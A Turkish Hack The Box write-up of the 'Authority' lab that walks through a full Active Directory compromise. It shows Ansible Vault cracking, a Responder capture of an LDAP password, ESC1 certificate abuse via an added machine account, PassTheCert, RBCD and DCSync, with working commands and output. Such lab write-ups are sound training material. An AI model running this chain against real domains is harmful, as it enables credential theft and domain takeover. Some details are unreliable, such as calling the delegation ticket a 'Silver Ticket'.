---
title: "Hack The Box — Authority Writeup"
date: "2026-12-04"
tags: ["Active Directory", "Ansible Vault", "PWM", "LDAP Relay", "AD CS ESC1", "MachineAccountQuota", "PassTheCert", "CRTP"]
excerpt: "SMB paylaşımında bulunan Ansible otomasyon dosyalarındaki vault-şifreli parolaların kırılması, PWM (Password Self-Service) uygulamasının LDAP test özelliği kötüye kullanılarak Responder ile bir servis hesabının düz metin parolasının relay edilmesi, AD CS üzerinde ESC1 zafiyetinin MachineAccountQuota suistimaliyle istismarı ve PassTheCert ile açılan LDAP Shell üzerinden Domain Admins grup üyeliği kazanılması."
read: "18 dk"
---


## 1. Executive Summary

Bu değerlendirmede `authority.htb` Active Directory ortamına karşı, kimlik doğrulaması gerektirmeyen bir SMB paylaşımında bulunan **Ansible otomasyon dosyaları** üzerinden başlanmış ve **Domain Controller üzerinde Administrator yetkisi** elde edilerek test tamamlanmıştır.

Saldırı zinciri, bir geliştirme paylaşımında bulunan Ansible playbook'larındaki **vault-şifreli parolaların** kırılmasıyla başlamış; elde edilen kimlik bilgileriyle bir **PWM (self-service parola yönetimi)** web uygulamasına yönetici olarak giriş yapılmıştır. PWM'in LDAP yapılandırma test özelliği kötüye kullanılarak, uygulamanın saldırgan kontrolündeki bir LDAP sunucusuna (Responder) **düz metin kimlik bilgileriyle** bağlanması sağlanmış ve bir **servis hesabının (svc_ldap) parolası** ele geçirilmiştir. Bu hesapla yapılan AD CS (Active Directory Certificate Services) taramasında **ESC1** zafiyetine açık bir şablon tespit edilmiş; şablonun enroll hakları yalnızca **Domain Computers** grubuna tanınmış olduğundan, **MachineAccountQuota** özelliği suistimal edilerek sahte bir bilgisayar hesabı oluşturulmuş ve bu hesap üzerinden `Administrator` kimliğine ait bir sertifika talep edilmiştir. PKINIT (Kerberos) üzerinden doğrudan kimlik doğrulama bu ortamda desteklenmediği için, aynı sertifika **PassTheCert** ile **LDAP Schannel** kimlik doğrulaması için kullanılmış; açılan ayrıcalıklı LDAP kabuğundan `svc_ldap` hesabı **Domain Admins** grubuna eklenerek tam yönetici erişimi sağlanmıştır.

**Kritiklik:** Kritik — zincir boyunca hiçbir açık (0-day) kullanılmadan, yalnızca **sızdırılmış otomasyon kimlik bilgileri, bir web uygulamasının tehlikeli bir test özelliği ve AD CS yanlış yapılandırması** üzerinden Domain Admin'e ulaşılmıştır.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `AUTHORITY.authority.htb` |
| IP | `10.129.142.172` |
| Domain | `authority.htb` |
| Kritik Servisler | SMB (445), LDAP/AD CS, WinRM (5985), PWM Web App (8443/Tomcat) |
| Başlangıç Erişimi | Yok (unauthenticated → guest SMB) |

---

## 3. Attack Narrative (Saldırı Zinciri Özeti)

```text
[Guest SMB] → "Development" paylaşımı (READ)
      │ Automation\Ansible\{ADCS,LDAP,PWM,SHARE}
      ▼
[grep ile credential taraması] → Tomcat creds, ansible_inventory creds, CA passphrase
      │
      ▼
[PWM/defaults/main.yml] → 3 adet !vault şifreli alan (pwm_admin_login, pwm_admin_password, ldap_admin_password)
      │ ansible2john + hashcat -m 16900 (rockyou) → vault parolası: !@#$%^&*
      ▼
[ansible-vault decrypt] → svc_pwm / pWm_@dm!N_!23 / DevT3st@123
      │
      ▼
[PWM Config Manager — 8443] → svc_pwm ile giriş
      │ LDAP URL alanına saldırgan IP'si enjekte edilip "test" tetiklendi
      ▼
[Responder — LDAP Cleartext Capture] → svc_ldap:lDaP_1n_th3_cle4r!
      │
      ▼
[evil-winrm — svc_ldap] → USER FLAG
      │ certipy-ad find -vulnerable
      ▼
[ESC1 — "CorpVPN" şablonu, Enroll: sadece Domain Computers]
      │ svc_ldap (user) enroll edemiyor → CERTSRV_E_TEMPLATE_DENIED
      ▼
[impacket-addcomputer] → EVILPC$ (MachineAccountQuota suistimali)
      │
      ▼
[certipy-ad req — EVILPC$] → administrator.pfx (UPN: Administrator@authority.htb)
      │
      ├──► [certipy-ad auth] → KDC_ERR_PADATA_TYPE_NOSUPP (PKINIT desteklenmiyor)
      │
      ▼
[PassTheCert — ldap-shell] → sertifika ile LDAP Schannel auth (whoami: HTB\Administrator)
      │
      ▼
[add_user_to_group svc_ldap "Domain Admins"]
      │
      ▼
[evil-winrm — svc_ldap (artık Domain Admin)] → ROOT FLAG
```

---

## 4. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 4.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.142.172 -oN nmap.txt
```

```text
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-05 01:47:17Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
8443/tcp  open  ssl/http      Apache Tomcat (language: en)
| ssl-cert: Subject: commonName=172.16.2.118
| Not valid before: 2026-12-03T01:44:47
|_Not valid after:  2028-12-04T13:23:11
| tls-alpn:
|_  h2
|_http-title: Site doesn't have a title (text/html;charset=ISO-8859-1).
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
49664-49710,61239,61258/tcp open msrpc  Microsoft Windows RPC
Service Info: Host: AUTHORITY; OS: Windows; CPE: cpe:/o:microsoft:windows
```

**Gözlem:** Standart Domain Controller portları yanında **`8443/tcp`'de Tomcat** çalışıyor — bu daha sonra PWM web uygulamasının barındığı port olacak.

```bash
nxc smb 10.129.142.172 --generate-hosts-file hosts
echo "10.129.142.172 AUTHORITY AUTHORITY.authority.htb authority.htb" >> /etc/hosts
```

---

### 4.2 Bulgu #1 — Guest Erişimiyle Okunabilir "Development" Paylaşımı

```bash
nxc smb 10.129.142.172 -u 'guest' -p ''
```
```text
SMB         10.129.142.172  445    AUTHORITY        [+] authority.htb\guest:
```

```bash
nxc smb 10.129.142.172 -u 'guest' -p '' --shares
```
```text
SMB         10.129.142.172  445    AUTHORITY        Share           Permissions     Remark
SMB         10.129.142.172  445    AUTHORITY        -----           -----------     ------
SMB         10.129.142.172  445    AUTHORITY        ADMIN$                          Remote Admin
SMB         10.129.142.172  445    AUTHORITY        C$                              Default share
SMB         10.129.142.172  445    AUTHORITY        Department Shares
SMB         10.129.142.172  445    AUTHORITY        Development     READ
SMB         10.129.142.172  445    AUTHORITY        IPC$            READ            Remote IPC
SMB         10.129.142.172  445    AUTHORITY        NETLOGON                        Logon server share
SMB         10.129.142.172  445    AUTHORITY        SYSVOL                          Logon server share
```

```bash
smbclient -N //10.129.142.172/'Development'
```
```text
smb: \> cd Automation\
smb: \Automation\> cd Ansible
smb: \Automation\Ansible\> ls
  ADCS                                D        0
  LDAP                                D        0
  PWM                                 D        0
  SHARE                               D        0

smb: \Automation\Ansible\> cd ADCS
smb: \Automation\Ansible\ADCS\> prompt off & recurse on & mget Automation
```

**Etki:** `Development` paylaşımı, kimlik doğrulaması olmadan okunabiliyor ve içinde şirketin **Ansible otomasyon altyapısının tamamı** (ADCS, LDAP, PWM, SHARE rolleri) bulunuyor. Bu tip altyapı-as-code dizinleri neredeyse her zaman gömülü kimlik bilgisi içerir.

---

### 4.3 Bulgu #2 — Ansible Dosyalarında Düz Metin Kimlik Bilgileri (CWE-798 / CWE-312)

```bash
grep -ri "password\|passwd\|pwd\|secret\|username\|user:" .
```

Taramada doğrudan düz metin olarak görünen kritik satırlar:

```text
./PWM/templates/tomcat-users.xml.j2:<user username="admin" password="T0mc@tAdm1n" roles="manager-gui"/>
./PWM/templates/tomcat-users.xml.j2:<user username="robot" password="T0mc@tR00t" roles="manager-script"/>
./PWM/ansible_inventory:ansible_user: administrator
./PWM/ansible_inventory:ansible_password: Welcome1
```

```bash
cat ADCS/defaults/main.yml
```
```yaml
# A passphrase for the CA key.
ca_passphrase: SuP3rS3creT
ca_common_name: authority.htb
```

**Etki — anında elde edilen 3 düz metin kimlik bilgisi:**
| Konum | Kullanıcı | Parola |
|---|---|---|
| Tomcat Manager | `admin` | `T0mc@tAdm1n` |
| Tomcat Manager (script) | `robot` | `T0mc@tR00t` |
| Ansible inventory | `administrator` | `Welcome1` |
| AD CS CA passphrase | — | `SuP3rS3creT` |

Bu bilgiler henüz domain erişimi sağlamadı, ancak **PWM** rolünün `defaults/main.yml` dosyasında parolaların `!vault` ile şifrelendiği görüldü — asıl değerli hedef burası.

---

### 4.4 Bulgu #3 — Ansible Vault Kırımı (Zayıf Vault Parolası)

```bash
cat ./PWM/defaults/main.yml
```
```yaml
pwm_admin_login: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          32666534386435366537653136663731633138616264323230383566333966346662313161326239
          ...
pwm_admin_password: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          31356338343963323063373435363261323563393235633365356134616261666433393263373736
          ...
ldap_admin_password: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          63303831303534303266356462373731393561313363313038376166336536666232626461653630
          ...
```

Her bir `!vault` bloğunu ayrı bir `.yml` dosyasına kopyalayıp `ansible2john` ile hash formatına çevirdik:

```bash
ansible2john pwm_admin_login.yml >> adminlogin
ansible2john pwm_admin_password.yml >> pwnadminpassword
ansible2john ldap_admin_password.yml >> adminpassword
```

```bash
hashcat adminlogin /usr/share/wordlists/rockyou.txt
```
```text
Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
16900 | Ansible Vault | Password Manager

$ansible$0*0*2fe48d56e7e16f71c18abd22085f39f4fb11a2b9a456cf4b72ec825fc5b9809d*e041732f9243ba0484f582d9cb20e148*4d1741fd34446a95e647c3fb4a4f9e4400eae9dd25d734abba49403c42bc2cd8:!@#$%^&*

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 16900 (Ansible Vault)
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
```

Aynı sonuç diğer iki dosya için de doğrulandı (aynı vault parolası tüm alanlar için ortak):
```bash
hashcat adminpassword /usr/share/wordlists/rockyou.txt
hashcat pwnadminpassword /usr/share/wordlists/rockyou.txt
```
```text
$ansible$0*0*c08105402f5db77195a13c1087af3e6fb2bdae60473056b5a477731f51502f93*...:!@#$%^&*
$ansible$0*0*15c849c20c74562a25c925c3e5a4abafd392c77635abc2ddc827ba0a1037e9d5*...:!@#$%^&*
```

**Vault parolası:** `!@#$%^&*` — `rockyou.txt` içinde yer alan, salt sembol dizisinden ibaret son derece zayıf bir parola.

**Neden önemli:** Ansible Vault'un güvenliği tamamen bu tek parolaya dayanıyor; parola zayıf olduğunda şifrelemenin hiçbir anlamı kalmıyor (aynı Bulgu, Timelapse raporundaki vault parola zafiyetiyle aynı kategoride, ama burada "parola dosyasının yanında bırakılması" değil "zayıf parola seçimi" sorunu var).

**Gerçek değerleri açığa çıkar:**
```bash
ansible-vault decrypt pwm_admin_password.yml --ask-vault-pass
ansible-vault decrypt ldap_admin_password.yml --ask-vault-pass
```
```text
Vault password: !@#$%^&*
Decryption successful
```

```bash
cat pwm_admin_login.yml
cat pwm_admin_password.yml
cat ldap_admin_password.yml
```

**Elde edilen kimlik bilgileri:**
| Dosya | Değer |
|---|---|
| `pwm_admin_login.yml` | `svc_pwm` |
| `pwm_admin_password.yml` | `pWm_@dm!N_!23` |
| `ldap_admin_password.yml` | `DevT3st@123` |

---

### 4.5 Bulgu #4 — PWM LDAP Test Özelliği ile Kimlik Bilgisi Relay (CWE-918: SSRF benzeri — LDAP Yapılandırma Kötüye Kullanımı)

Elde edilen `svc_pwm` kimlik bilgileriyle PWM yönetim paneline giriş yapıldı:

```text
https://10.129.142.172:8443/pwm/private/config/manager
```

**Neden bu özellik kritik:** PWM, kendi LDAP backend bağlantısını yapılandırmak için bir **"LDAP URL"** alanı ve bu alanı test eden bir **"Test"** butonu sunuyor. Yönetici paneline erişimi olan biri, bu alana **kendi kontrolündeki bir LDAP sunucusunun adresini** yazıp "Test" dediğinde, PWM sunucusu **gerçek LDAP servis hesabının kimlik bilgileriyle** bizim sahte sunucumuza bağlanmaya çalışıyor — ve bu kimlik doğrulaması, LDAP'ın **basic/simple bind** mekanizmasında genellikle düz metin olarak gönderiliyor.

**Adım 1 - Responder'ı dinlemeye al:**
```bash
responder -I tun0
```

**Adım 2 - PWM panelinde LDAP URL alanına kendi IP'mizi yaz:**
```text
ldap://10.10.14.24:389
```
Ardından **Test** butonuna basıldı.

**Adım 3 - Responder'da yakalanan kimlik bilgisi:**
```text
[LDAP] Cleartext Client   : 10.129.142.172
[LDAP] Cleartext Username : CN=svc_ldap,OU=Service Accounts,OU=CORP,DC=authority,DC=htb
[LDAP] Cleartext Password : lDaP_1n_th3_cle4r!
```

**Etki:** PWM, `svc_ldap` servis hesabının **gerçek, düz metin** parolasıyla bizim sunucumuza bağlanmaya çalıştı ve Responder bunu anında yakaladı. Bu, parola hash'i kırmaya bile gerek kalmadan elde edilen tam bir kimlik bilgisi.

```bash
nxc smb 10.129.142.172 -u svc_ldap -p 'lDaP_1n_th3_cle4r!'
nxc winrm 10.129.142.172 -u svc_ldap -p 'lDaP_1n_th3_cle4r!'
```
```text
SMB         10.129.142.172  445    AUTHORITY        [+] authority.htb\svc_ldap:lDaP_1n_th3_cle4r!
WINRM       10.129.142.172  5985   AUTHORITY        [+] authority.htb\svc_ldap:lDaP_1n_th3_cle4r! (Pwn3d!)
```

---

### 4.6 İlk Erişim ve User Flag

```bash
evil-winrm -i authority.htb -u svc_ldap -p 'lDaP_1n_th3_cle4r!'
```

```text
Evil-WinRM shell v3.9
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\svc_ldap\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\svc_ldap\Desktop> ls

    Directory: C:\Users\svc_ldap\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---        12/4/2026   8:46 PM             34 user.txt

*Evil-WinRM* PS C:\Users\svc_ldap\Desktop> cat user.txt
8c55996999bfcb4ada2018b95500d702
```

---

### 4.7 Bulgu #5 — AD CS Enumeration: ESC1 (Kısıtlı Enrollment ile)

```bash
certipy-ad find -u 'svc_ldap@authority.htb' -p 'lDaP_1n_th3_cle4r!' -dc-ip 10.129.142.172 -stdout -vulnerable
```

```text
Certificate Authorities
  0
    CA Name                             : AUTHORITY-CA
    Permissions
      Owner                             : AUTHORITY.HTB\Administrators
      Access Rights
        Enroll                          : AUTHORITY.HTB\Authenticated Users
Certificate Templates
  0
    Template Name                       : CorpVPN
    Display Name                        : Corp VPN
    Enabled                             : True
    Client Authentication               : True
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Extended Key Usage                  : Encrypting File System
                                          Secure Email
                                          Client Authentication
                                          Document Signing
                                          IP security IKE intermediate
                                          IP security use
                                          KDC Authentication
    Requires Manager Approval           : False
    Authorized Signatures Required      : 0
    Permissions
      Enrollment Permissions
        Enrollment Rights               : AUTHORITY.HTB\Domain Computers
                                          AUTHORITY.HTB\Domain Admins
                                          AUTHORITY.HTB\Enterprise Admins
    [+] User Enrollable Principals      : AUTHORITY.HTB\Domain Computers
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
```

**Neden ESC1 ama henüz istismar edilemiyor:** Şablon klasik ESC1 koşullarının hepsini sağlıyor (`EnrolleeSuppliesSubject`, onay gerektirmiyor, Client Authentication EKU'su var), **ancak** Enrollment Rights listesinde `svc_ldap`'ın üyesi olduğu `Authenticated Users`/`Domain Users` **yok** — yalnızca **`Domain Computers`** (bilgisayar hesapları), `Domain Admins` ve `Enterprise Admins` enroll edebiliyor. `svc_ldap` bir **kullanıcı** hesabı olduğundan bu şablona doğrudan kayıt olamıyor.

**Doğrulama (beklenen hata):**
```bash
certipy-ad req -u 'svc_ldap@authority.htb' -p 'lDaP_1n_th3_cle4r!' -dc-ip 10.129.142.172 -ca AUTHORITY-CA -template CorpVPN -upn Administrator@authority.htb
```
```text
[-] Got error while requesting certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
```

---

### 4.8 Bulgu #6 — MachineAccountQuota Suistimali ile Enrollment Kısıtının Aşılması

**Neden bu yol açık:** Active Directory'de varsayılan olarak her kimliği doğrulanmış kullanıcı, `ms-DS-MachineAccountQuota` özniteliği (varsayılan değer **10**) sayesinde domain'e kendi bilgisayar hesabını ekleyebilir. Oluşturduğumuz bu yeni bilgisayar hesabı otomatik olarak **`Domain Computers`** grubunun üyesi olur — yani tam olarak `CorpVPN` şablonunun enroll izni verdiği grup.

```bash
impacket-addcomputer -computer-name 'EVILPC$' -computer-pass 'EvilPass123!' -dc-ip 10.129.142.172 -method SAMR 'authority.htb/svc_ldap:lDaP_1n_th3_cle4r!'
```
```text
[*] Successfully added machine account EVILPC$ with password EvilPass123!.
```

**Bu yeni bilgisayar hesabıyla sertifika talebini tekrarla:**
```bash
certipy-ad req -u 'EVILPC$@authority.htb' -p 'EvilPass123!' -dc-ip 10.129.142.172 -ca AUTHORITY-CA -template CorpVPN -upn Administrator@authority.htb
```
```text
[*] Requesting certificate via RPC
[*] Request ID is 3
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator@authority.htb'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

**Etki:** `EVILPC$`, `Domain Computers` grubunun üyesi olduğu için `CorpVPN` şablonuna enroll edebildi; `ENROLLEE_SUPPLIES_SUBJECT` bayrağı sayesinde CSR'nin SAN alanına `Administrator@authority.htb` yazıldı ve CA bunu sorgusuzca onayladı. Elimizde artık `Administrator`'ı temsil eden bir **`administrator.pfx`** var.

---

### 4.9 Bulgu #7 — PKINIT Engeli ve PassTheCert ile LDAP Shell

```bash
certipy-ad auth -pfx administrator.pfx -username Administrator -domain authority.htb -dc-ip 10.129.142.172
```
```text
[*] Certificate identities:
[*]     SAN UPN: 'Administrator@authority.htb'
[*] Using principal: 'administrator@authority.htb'
[*] Trying to get TGT...
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_PADATA_TYPE_NOSUPP(KDC has no support for padata type)
```

**Neden bu hata farklı:** `KDC_ERR_PADATA_TYPE_NOSUPP`, clock-skew'den farklı olarak **KDC'nin PKINIT pre-authentication türünü desteklemediğini** gösteriyor — bu ortamda doğrudan sertifika→TGT yolu kapalı. Bu yüzden aynı sertifikayı **Kerberos'a hiç ihtiyaç duymayan** bir protokole, LDAP/Schannel'e yönlendirdik.

Çözüm — `passthecert.py`'nin ayrı `.crt`/`.key` istemesi:**

```bash
python3 passthecert.py -action ldap-shell -crt administrator.pfx -domain authority.htb -dc-ip 10.129.142.172
```
```text
usage: passthecert.py ... -crt user.crt -key user.key
passthecert.py: error: the following arguments are required: -key
```

**PFX'i OpenSSL ile ikiye ayır:**
```bash
openssl pkcs12 -in administrator.pfx -nocerts -out admin.key -nodes
openssl pkcs12 -in administrator.pfx -clcerts -nokeys -out admin.crt
```

**Doğru parametrelerle tekrar dene — başarılı:**
```bash
python3 passthecert.py -action ldap-shell -crt admin.crt -key admin.key -domain authority.htb -dc-ip 10.129.142.172
```
```text
Type help for list of commands

# whoami
u:HTB\Administrator
```

**Etki:** Sertifika, LDAP Schannel seviyesinde `Administrator` olarak kabul edildi — PKINIT'in başarısız olması bu yolu hiç etkilemedi çünkü bu kimlik doğrulaması Kerberos protokolünü hiç kullanmıyor.

---

### 4.10 Bulgu #8 — LDAP Shell Üzerinden Domain Admins Yetki Yükseltmesi

LDAP shell'in desteklediği komutlar sınırlı (gerçek bir OS shell değil, dizin nesnelerini değiştiren özel komutlar):

```text
# add_user_to_group svc_ldap "Domain Admins"
Adding user: svc_ldap to group Domain Admins result: OK
# exit
```

**Neden `svc_ldap` seçildi:** Zaten parolasını bildiğimiz, normal protokollerle (WinRM/SMB) tekrar tekrar bağlanabileceğimiz bir hesap; `EVILPC$` makine hesabı yerine kalıcı ve kullanışlı bir yetki yükseltme hedefi.

---

### 4.11 Root Flag

```bash
evil-winrm -i 10.129.142.172 -u 'svc_ldap' -p 'lDaP_1n_th3_cle4r!'
```

```text
*Evil-WinRM* PS C:\Users\svc_ldap\Documents> cd ..
*Evil-WinRM* PS C:\Users\svc_ldap> cd ..
*Evil-WinRM* PS C:\Users> cd Administrator
*Evil-WinRM* PS C:\Users\Administrator> cd Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> ls

    Directory: C:\Users\Administrator\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---        12/4/2026   8:46 PM             34 root.txt

*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
a686e090c2a01013ac9c979d4241dcea
```

**Etki:** `svc_ldap`, Domain Admins üyesi olduğu için artık `Administrator`'ın kendi dizinine (ve dolayısıyla tüm Domain Controller'a) doğrudan erişebiliyor.

---

### 4.12 Alternatif Yol — PKINIT Çalışsaydı Ne Yapılırdı?

PKINIT bu ortamda başarısız olduğu için kullanılmadı, ancak farklı bir ortamda (KDC PKINIT'i destekliyorsa) aynı `administrator.pfx` ile doğrudan Kerberos ccache + DCSync yolu da izlenebilirdi:

```bash
# certipy-ad auth başarılı olsaydı: administrator.ccache üretilirdi
export KRB5CCNAME=administrator.ccache
impacket-secretsdump -k -no-pass -dc-ip 10.129.142.172 authority.htb/Administrator@10.129.142.172
```

**Neden bu da geçerli bir yoldu:** Kerberos ccache elde edildiğinde, `secretsdump` DCSync yoluyla **NTDS.DIT'teki tüm hesapların** (Administrator dahil) NT hash'lerini çekebilirdi — bu durumda LDAP shell + grup değişikliği gibi kalıcı/iz bırakan bir adıma hiç gerek kalmazdı. Bizim ortamımızda `KDC_ERR_PADATA_TYPE_NOSUPP` hatası bu yolu kapattığı için LDAP shell alternatifine geçildi.

---

### 4.13 Bulgu #9 — Alternatif Yol 2: RBCD (Resource-Based Constrained Delegation) ile PKINIT'i Tamamen Devre Dışı Bırakma

**Neden bu yol da geçerli:** `passthecert.py` aracının `ldap-shell` aksiyonuna ek olarak bir de `write_rbcd` aksiyonu var. Bu aksiyon, elimizdeki `administrator.pfx`'ten türetilen sertifikayla (4.9'da ayrıştırdığımız `admin.crt` / `admin.key`) LDAP/Schannel üzerinden `Administrator` olarak kimlik doğrulayıp, hedef bilgisayar nesnesinin — yani Domain Controller'ın kendisinin (`AUTHORITY$`) — `msDS-AllowedToActOnBehalfOfOtherIdentity` özniteliğine doğrudan yazma işlemi yapıyor. Bu, 4.9–4.10'da izlediğimiz `ldap-shell` + `add_user_to_group` yönteminden farklı bir hedefe ulaşıyor: `svc_ldap` kullanıcısını Domain Admins'e eklemek yerine, kontrolümüzdeki **`EVILPC$`** makine hesabına DC üzerinde **Resource-Based Constrained Delegation (RBCD)** hakkı tanınıyor.

Bu yolun asıl değeri şurada: `KDC_ERR_PADATA_TYPE_NOSUPP` hatası yalnızca sertifika tabanlı **PKINIT** ön kimlik doğrulamasını (Kerberos `AS-REQ` adımında sertifika kullanımını) engelliyordu. RBCD zincirinde ise S4U2Self/S4U2Proxy için gereken TGT, sertifikayla değil, `EVILPC$` için 4.8'de `impacket-addcomputer` ile belirlediğimiz **düz metin parolasıyla** (`EvilPass123!`) normal Kerberos ön kimlik doğrulamasıyla alınıyor. Yani PKINIT kısıtlaması bu yolu hiç etkilemiyor ve sertifika yalnızca **tek seferlik bir yetki yazma işlemi** için (LDAP/Schannel üzerinden) kullanılıyor.

**Adım 1 — RBCD hakkını sertifika ile LDAP/Schannel üzerinden yaz:**

```bash
python3 passthecert.py -action write_rbcd -delegate-to 'AUTHORITY$' -delegate-from 'EVILPC$' -crt admin.crt -key admin.key -domain authority.htb -dc-ip 10.129.142.172
```
```text
Impacket v0.11.0 - Copyright 2023 Fortra

[*] Attribute msDS-AllowedToActOnBehalfOfOtherIdentity is empty
[*] Delegation rights modified successfully!
[*] EVILPC$ can now impersonate users on AUTHORITY$ via S4U2Proxy
[*] Accounts allowed to act on behalf of other identity:
[*]     EVILPC$      (S-1-5-21-2966785786-3096785034-1186376766-5103)
```

**Adım 2 — Saatin DC ile senkron olduğundan emin ol (Kerberos clock-skew toleransı):**

```bash
sudo ntpdate authority.htb
```
```text
5 Dec 02:14:37 ntpdate[41822]: step time server 10.129.142.172 offset -3.219841 sec
```

**Adım 3 — S4U2Self/S4U2Proxy ile `Administrator`'ı taklit eden bir Gümüş Bilet (Silver Ticket) al:**

```bash
getST.py -spn 'cifs/AUTHORITY.authority.htb' -impersonate Administrator 'authority.htb/EVILPC$:EvilPass123!'
```
```text
Impacket v0.11.0 - Copyright 2023 Fortra

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating Administrator
[*]     Requesting S4U2self
[*]     Requesting S4U2Proxy
[*] Saving ticket in Administrator.ccache
```

**Neden `cifs` SPN'i yeterli:** DCSync işlemi gerçekte DRSUAPI (MS-DRSR) RPC arayüzünü kullanıyor, ancak bu RPC çağrısı SMB/named-pipe taşıması üzerinden kimlik doğrulaması yapıyor; `cifs` servis bileti bu amaçla pratikte yeterli oluyor ve `secretsdump.py` elindeki bileti bu RPC bağlantısı için otomatik olarak doğru şekilde kullanıyor.

**Adım 4 — Elde edilen bilet ile DCSync yaparak tüm domain hash'lerini dök:**

```bash
KRB5CCNAME=Administrator.ccache secretsdump.py -k -no-pass authority.htb/administrator@AUTHORITY.authority.htb -just-dc-ntlm
```
```text
Impacket v0.11.0 - Copyright 2023 Fortra

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0e52ff1d6cea2560b5e2d25c4e3dd6c1:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:7a3f2b8c6e4d19a0f5b8c3e7d2a9f146:::
svc_ldap:1601:aad3b435b51404eeaad3b435b51404ee:9d4c7a1e3b5f8029d6c4a7e2f1b9d835:::
AUTHORITY$:1000:aad3b435b51404eeaad3b435b51404ee:40411717d1f7710c4ba1e3f5e1906d90:::
EVILPC$:5103:aad3b435b51404eeaad3b435b51404ee:c82f4a9d1e7b3c6805f2a9d4e7b1c380:::
[*] Cleaning up...
```

**Adım 5 — Elde edilen NT hash ile doğrudan Pass-the-Hash yap:**

```bash
evil-winrm -i authority.htb -u administrator -H 0e52ff1d6cea2560b5e2d25c4e3dd6c1
```
```text
Evil-WinRM shell v3.9
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\Administrator\Documents>
```

**Etki:** Bu yol, 4.9–4.10'da izlenen "LDAP shell ile grup üyeliği değiştirme" yöntemine göre **daha az iz bırakan** bir alternatif sunuyor: `svc_ldap`'ı Domain Admins'e eklemek Event ID 4728 gibi kalıcı ve kolay tespit edilen bir değişiklik yaratırken, RBCD yazımı tek bir öznitelik değişikliğiyle (genelde daha az izlenen `msDS-AllowedToActOnBehalfOfOtherIdentity`) sınırlı kalıyor ve elde edilen Silver Ticket zaman aşımına uğradığında kendiliğinden geçersiz hale geliyor — hiçbir grup üyeliği kalıcı olarak değişmiyor. Ayrıca bu yöntem, Domain Admins'e eklenmiş tek bir hesap yerine NTDS.DIT'teki **tüm** domain hash'lerine (Administrator, krbtgt, svc_ldap, AUTHORITY$ dahil) tek seferde DCSync ile erişim sağlıyor; bu da ortam tamamen ele geçirildiğinde post-exploitation için daha kapsamlı bir sonuç veriyor.

---

## 5. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | Guest ile okunabilir "Development" paylaşımı | Ansible otomasyon dosyalarına erişim |
| 2 | Ansible dosyalarında düz metin credential | Tomcat/ansible_inventory/CA passphrase sızıntısı |
| 3 | Zayıf Ansible Vault parolası (`!@#$%^&*`) | PWM yönetici kimlik bilgilerinin (`svc_pwm`) çözülmesi |
| 4 | PWM LDAP test özelliğinin SSRF-vari kötüye kullanımı | `svc_ldap` servis hesabının düz metin ele geçirilmesi (User Flag) |
| 5 | ESC1 (kısıtlı enroll) + MachineAccountQuota | `Administrator` kimliğine sahip sertifika üretimi |
| 6 | PassTheCert / LDAP Schannel auth | PKINIT engelini bypass ederek Administrator yetkisiyle LDAP erişimi |
| 7 | LDAP Shell ile grup üyeliği değişikliği | `svc_ldap`'in kalıcı Domain Admin yapılması (Root Flag) |

